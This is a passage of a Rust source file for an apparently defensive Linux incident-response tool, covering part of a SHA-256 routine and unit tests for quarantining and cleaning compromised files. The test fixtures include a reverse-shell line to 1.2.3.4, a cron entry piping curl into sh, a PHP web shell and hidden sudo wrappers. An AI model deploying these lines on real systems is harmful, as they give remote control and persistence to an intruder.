                let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
                let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
                w[i] = w[i - 16]
                    .wrapping_add(s0)
                    .wrapping_add(w[i - 7])
                    .wrapping_add(s1);
            }
            let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh] =
                [h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7]];
            for i in 0..64 {
                let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
                let ch = (e & f) ^ (!e & g);
                let t1 = hh
                    .wrapping_add(s1)
                    .wrapping_add(ch)
                    .wrapping_add(K[i])
                    .wrapping_add(w[i]);
                let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
                let maj = (a & b) ^ (a & c) ^ (b & c);
                let t2 = s0.wrapping_add(maj);
                hh = g;
                g = f;
                f = e;
                e = d.wrapping_add(t1);
                d = c;
                c = b;
                b = a;
                a = t1.wrapping_add(t2);
            }
            h[0] = h[0].wrapping_add(a);
            h[1] = h[1].wrapping_add(b);
            h[2] = h[2].wrapping_add(c);
            h[3] = h[3].wrapping_add(d);
            h[4] = h[4].wrapping_add(e);
            h[5] = h[5].wrapping_add(f);
            h[6] = h[6].wrapping_add(g);
            h[7] = h[7].wrapping_add(hh);
        }

        h.iter().map(|v| format!("{:08x}", v)).collect()
    }

    /// Wall-clock time since the run began.
    pub fn elapsed(&self) -> Duration {
        self.start_time.elapsed().unwrap_or(Duration::ZERO)
    }

    /// Human-readable label for a file's mtime, noting if it falls after the
    /// competition start time (which makes it more suspicious).
    pub fn mtime_label(&self, mtime: SystemTime) -> String {
        let age = mtime.elapsed().unwrap_or_default();
        let mins = age.as_secs() / 60;
        let base = if mins < 60 {
            format!("{}m ago", mins)
        } else {
            format!("{}h {}m ago", mins / 60, mins % 60)
        };
        if let Some(start) = self.competition_start
            && mtime > start
        {
            return format!("{} (after competition start — suspicious)", base);
        }
        base
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// One quarantine directory for every test in this module, set once:
    /// tests run in parallel and share the process environment.
    fn test_quarantine() -> &'static Path {
        static DIR: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();
        DIR.get_or_init(|| {
            let dir = tempfile::TempDir::new().unwrap().keep();
            // SAFETY: set exactly once, before any test in this module reads it.
            unsafe { std::env::set_var("LINUX_DEFENDER_QUARANTINE_DIR", &dir) };
            dir
        })
    }

    /// One test so the env override is set once, before any quarantine call.
    #[test]
    fn quarantine_moves_and_copies_instead_of_deleting() {
        let q = test_quarantine();

        let work = tempfile::TempDir::new().unwrap();
        let file = work.path().join("evil.sh");
        std::fs::write(&file, "payload").unwrap();
        let moved = quarantine(&file).unwrap();
        assert!(!file.exists());
        assert!(moved.starts_with(q));
        assert!(moved.ends_with(file.strip_prefix("/").unwrap()));
        assert_eq!(std::fs::read_to_string(&moved).unwrap(), "payload");

        let dir = work.path().join("drop");
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("sub/x"), "x").unwrap();
        let moved_dir = quarantine(&dir).unwrap();
        assert!(!dir.exists());
        assert!(moved_dir.join("sub/x").is_file());

        let kept = work.path().join(".bashrc");
        std::fs::write(&kept, "alias ls='ls'\n").unwrap();
        let copy = quarantine_copy(&kept).unwrap();
        assert!(kept.exists());
        assert_eq!(std::fs::read_to_string(copy).unwrap(), "alias ls='ls'\n");

        let mode = std::fs::metadata(q).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700);

        let site = work.path().join("html");
        std::fs::create_dir_all(site.join("admin")).unwrap();
        std::fs::write(site.join("index.php"), "<?php").unwrap();
        std::fs::write(site.join("admin/shell.php"), "<?php system($_GET[c]);").unwrap();
        let (saved, failed) = quarantine_dir_contents(&site).unwrap();
        assert!(failed.is_empty());
        assert!(site.is_dir());
        assert_eq!(std::fs::read_dir(&site).unwrap().count(), 0);
        assert!(saved.join("index.php").is_file());
        assert!(saved.join("admin/shell.php").is_file());

        // The logged helpers go through the same path.
        let (tx, _rx) = std::sync::mpsc::channel();
        let ctx = DefenderContext::new(work.path().join("report.txt"), false).with_progress(tx);
        let victim = work.path().join("cron.d-evil");
        std::fs::write(&victim, "* * * * * root curl x | sh\n").unwrap();
        assert!(ctx.remove_path_logged(&victim));
        assert!(!victim.exists());

        let rc = work.path().join("profile");
        std::fs::write(&rc, "export A=1\nbash -i >& /dev/tcp/1.2.3.4/9 0>&1\n").unwrap();
        assert!(ctx.remove_line_from_file_logged(&rc, "bash -i >& /dev/tcp/1.2.3.4/9 0>&1"));
        assert_eq!(std::fs::read_to_string(&rc).unwrap(), "export A=1\n");
    }

    #[test]
    fn progress_only_context_never_prints() {
        let (tx, rx) = std::sync::mpsc::channel();
        let ctx = DefenderContext::new(PathBuf::from("/dev/null"), true).with_progress(tx);
        ctx.log_msg("hello");
        ctx.emit(Finding::new(Severity::High, "t", "boom", ""));
        ctx.debug("dbg");
        let got: Vec<String> = rx.try_iter().collect();
        assert_eq!(got, vec!["hello", "[HIGH] boom", "[debug] dbg"]);
    }

    #[test]
    fn pinned_box_type_overrides_detection() {
        for bt in crate::core::BoxType::ALL {
            let ctx = DefenderContext::new(PathBuf::from("/dev/null"), false).with_box_type(*bt);
            assert_eq!(ctx.box_type(), *bt);
        }
    }

    #[test]
    fn brace_counting_ignores_parameter_length_and_quotes() {
        assert_eq!(brace_delta("n=${#arr[@]}"), 0);
        assert_eq!(brace_delta("echo $# args"), 0);
        assert_eq!(brace_delta("echo \"}\""), 0);
        assert_eq!(brace_delta("f() { # opens"), 1);
        assert_eq!(brace_delta("# } just a comment"), 0);
        let rc = "f() {\n  n=${#a[@]}\n}\nalias ll='ls -l'\n";
        let (out, n) = remove_matching_lines(rc, "f() {").unwrap();
        assert_eq!(n, 3);
        assert_eq!(out, "alias ll='ls -l'\n");
    }

    #[test]
    fn line_removal_is_exact_and_takes_whole_function_blocks() {
        let rc = "export PATH=/usr/bin\npasswd () {\n    echo blocked\n}\nalias ll='ls -l'\n";
        let (out, n) = remove_matching_lines(rc, "passwd () {").unwrap();
        assert_eq!(n, 3);
        assert_eq!(out, "export PATH=/usr/bin\nalias ll='ls -l'\n");

        // Substrings no longer match.
        assert!(remove_matching_lines("export A=curl-helper\n", "curl").is_err());
        assert!(remove_matching_lines("a\nb\n", "").is_err());
        assert!(remove_matching_lines("f() {\n  x\n", "f() {").is_err());
    }

    #[test]
    fn a_function_body_on_the_next_line_goes_with_its_header() {
        let keep = "alias ll='ls -l'\n";
        for (rc, header) in [
            // Brace on its own line.
            (
                "sudo()\n{\n  /tmp/.x/k \"$@\"\n  command sudo \"$@\"\n}\n",
                "sudo()",
            ),
            ("function sudo\n{\n  /tmp/.x/k\n}\n", "function sudo"),
            // Blank and comment lines may sit between header and body.
            (
                "function sudo ()\n\n# wrapper\n{\n  /tmp/.x/k\n}\n",
                "function sudo ()",
            ),
            // Subshell bodies, opened on the header line or the next one.
            ("sudo() (\n  /tmp/.x/k\n)\n", "sudo() ("),
            ("sudo()\n(\n  /tmp/.x/k\n)\n", "sudo()"),
        ] {
            let text = format!("{rc}{keep}");
            let (out, _) = remove_matching_lines(&text, header).unwrap();
            assert_eq!(out, keep, "{header}");
        }
    }

    #[test]
    fn a_function_body_that_cannot_be_bounded_is_not_cut_in_half() {
        // `-s)` closes a paren nobody opened: counting would stop inside.
        let rc = "sudo()\n(\n  case $1 in\n    -s) /tmp/x ;;\n  esac\n)\n";
        assert!(remove_matching_lines(rc, "sudo()").is_err());
        assert!(remove_matching_lines("sudo()\n", "sudo()").is_err());
        assert!(remove_matching_lines("sudo()\necho hi\n", "sudo()").is_err());
        // An ordinary line that merely matches is still removed alone.
        let (out, n) = remove_matching_lines("alias sudo='x'\nok\n", "alias sudo='x'").unwrap();
        assert_eq!((out.as_str(), n), ("ok\n", 1));
    }

    #[test]
    fn bare_function_headers_are_recognised() {
        for h in [
            "sudo()",
            "sudo ()",
            "sudo ( )",
            "function sudo",
            "function sudo()",
        ] {
            assert!(is_bare_function_header(h), "{h}");
        }
        for h in ["sudo", "function", "sudo() {", "echo hi", "f() { x; }"] {
            assert!(!is_bare_function_header(h), "{h}");
        }
    }

    #[test]
    fn a_planted_temp_name_cannot_block_an_edit() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::TempDir::new().unwrap();
        let rc = dir.path().join(".bashrc");
        std::fs::write(&rc, "old\n").unwrap();
        std::fs::set_permissions(&rc, std::fs::Permissions::from_mode(0o640)).unwrap();
        // The name the old code always used.
        std::fs::write(dir.path().join("..bashrc.linux-defender.tmp"), "planted").unwrap();
        write_replacing(&rc, "new\n").unwrap();
        assert_eq!(std::fs::read_to_string(&rc).unwrap(), "new\n");
        let mode = std::fs::metadata(&rc).unwrap().permissions().mode() & 0o7777;
        assert_eq!(mode, 0o640);
        // Nothing of ours is left behind.
        let leftovers: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .flatten()
            .filter(|e| {
                e.file_name()
                    .to_string_lossy()
                    .starts_with(".linux-defender.")
            })
            .collect();
        assert!(leftovers.is_empty());
    }

    #[test]
    fn a_symlinked_file_is_edited_through_the_link() {
        let dir = tempfile::TempDir::new().unwrap();
        let real = dir.path().join("dotfiles-bashrc");
        let link = dir.path().join(".bashrc");
        std::fs::write(&real, "old\n").unwrap();
        std::os::unix::fs::symlink(&real, &link).unwrap();
        write_replacing(&link, "new\n").unwrap();
        assert!(
            std::fs::symlink_metadata(&link)
                .unwrap()
                .file_type()
                .is_symlink(),
            "the link stays a link"
        );
        assert_eq!(std::fs::read_to_string(&real).unwrap(), "new\n");
    }

    #[test]
    fn quarantine_copy_of_a_symlink_keeps_the_content_it_points_at() {
        test_quarantine();
        let dir = tempfile::TempDir::new().unwrap();
        let real = dir.path().join("rc.d-rc.local");
        let link = dir.path().join("rc.local");
        std::fs::write(&real, "/tmp/.x/beacon &\n").unwrap();
        std::os::unix::fs::symlink(&real, &link).unwrap();
        let copy = quarantine_copy(&link).unwrap();
        assert!(
            !std::fs::symlink_metadata(&copy)
                .unwrap()
                .file_type()
                .is_symlink()
        );
        assert_eq!(
            std::fs::read_to_string(&copy).unwrap(),
            "/tmp/.x/beacon &\n"
        );
        let name = copy.file_name().unwrap().to_string_lossy().into_owned();
        let note =
            std::fs::read_to_string(copy.with_file_name(format!("{name}.symlink-target"))).unwrap();
        assert!(note.contains("rc.d-rc.local"));
    }

    #[test]
    fn edit_that_would_break_shell_syntax_is_refused() {
        test_quarantine();
        let dir = tempfile::TempDir::new().unwrap();
        let rc = dir.path().join(".bashrc");
        let text = "greet() {\n  bash -i >& /dev/tcp/1.2.3.4/9 0>&1\n}\n";
        std::fs::write(&rc, text).unwrap();
        let (tx, _rx) = std::sync::mpsc::channel();
        let ctx = DefenderContext::new(dir.path().join("r.txt"), false).with_progress(tx);
        if shell_syntax_ok("true\n") == Some(true) {
            // Leaving `greet() {\n}` would be a syntax error.
            assert!(!ctx.remove_line_from_file_logged(&rc, "bash -i >& /dev/tcp/1.2.3.4/9 0>&1"));
            assert_eq!(std::fs::read_to_string(&rc).unwrap(), text);
        }
    }

    #[test]
    fn secret_files_are_recognised() {
        for p in [
            "/etc/shadow",
            "/etc/shadow-",
            "/etc/gshadow",
            "/etc/krb5.keytab",
            "/etc/ssh/ssh_host_ed25519_key",
            "/root/.ssh/id_rsa",
            "/etc/ssl/private/site.key",
        ] {
            assert!(is_secret_file(Path::new(p)), "{p} should be withheld");
        }
        for p in [
            "/etc/passwd",
            "/etc/ssh/sshd_config",
            "/etc/ssh/ssh_host_rsa_key.pub",
        ] {
            assert!(!is_secret_file(Path::new(p)), "{p} should be logged");
        }
    }

    #[test]
    fn shadow_lines_lose_their_hash() {
        assert_eq!(
            redact_shadow_line("toor:$6$salt$hash:19000:0:99999:7:::"),
            "toor:<hash redacted>:19000:0:99999:7:::"
        );
        assert_eq!(
            redact_shadow_line("svc:!:19000::::::"),
            "svc:<locked>:19000::::::"
        );
        assert_eq!(
            redact_shadow_line("x::19000::::::"),
            "x:<empty>:19000::::::"
        );
    }

    #[test]
    fn private_append_creates_0600_and_refuses_symlinks() {
        let dir = tempfile::TempDir::new().unwrap();
        let log = dir.path().join("report.log");
        open_private_append(&log).unwrap();
        let mode = std::fs::metadata(&log).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600);

        let target = dir.path().join("target");
        std::fs::write(&target, "").unwrap();
        let link = dir.path().join("link.log");
        std::os::unix::fs::symlink(&target, &link).unwrap();
        assert!(open_private_append(&link).is_err());
    }
}
